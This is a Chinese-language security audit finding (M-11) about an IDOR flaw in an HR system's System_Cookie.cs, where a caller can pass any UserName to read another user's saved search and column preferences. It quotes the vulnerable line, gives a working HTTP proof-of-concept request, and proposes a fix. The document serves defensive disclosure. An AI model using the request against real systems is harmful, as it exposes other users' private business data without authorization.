# M-11 `System_Cookie` 可指定他人 `UserName` 读取偏好

| 项 | 值 |
|---|---|
| **严重性** | Low (CVSS 3.1 估算 4.3 — `AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N`) |
| **漏洞类型** | CWE-639 越权访问 (IDOR) |
| **前置条件** | 任意已登录账号 |
| **影响** | 读取他人的搜索条件、列表列配置、排序偏好等 |
| **位置** | `src_HRTL_System/HRTL_System/System_Cookie.cs:125-147` |
| **PCAP** | `pcap/M11-cookie-pref-idor.pcapng`（3.4 KB） |
| **执行日志** | `pcap/M11-cookie-pref-idor.log` |
| **重放脚本** | `probe_M11.sh` |
| **状态** | 已在本地实例复现 |

---

## 1. 漏洞代码

`System_Cookie.cs:130`：

```csharp
string text = (string.IsNullOrWhiteSpace(hr.UserName) ? (await sc.Get_UserName()) : hr.UserName);
```

"`UserName` 为空才用会话身份" —— 只要请求体里给了 `UserName`，就用**攻击者指定的那个人**。

`hr.Cate` 同样来自请求体，可取任意键（`SearchClient`、`ShowCol$:$Client`、`ListSort$:$Client` 等）。

## 2. 利用与证据

```http
# 甲读自己的搜索偏好（无此键）
POST /AJAX/Data.ashx
Cookie: userToken=ckt          # ck_a
FormName=System_Cookie&Command=Get_Content
Data={"UserName":"ck_a","Cate":"SearchClient"}
→ （空）

# 甲指定 ck_b 读乙的偏好
Data={"UserName":"ck_b","Cate":"SearchClient"}
→ 乙的私密搜索条件-大客户名单
```

## 3. 危害

- 泄漏他人的**搜索条件**（常含客户名、金额阈值等业务敏感信息）、**列配置**、**排序偏好**；
- 攻击者据此推断同事在跟哪些客户、关注什么指标；
- 影响面小于 M-1/M-2（仅偏好数据，非业务实体），故定 Low。

## 4. 修复

```csharp
// Get_Content 只能读自己；跨用户读取必须 admin 且记审计
string text = await sc.Get_UserName();
if (!string.IsNullOrWhiteSpace(hr.UserName) && hr.UserName != text)
    return "";        // 或要求 admin
```
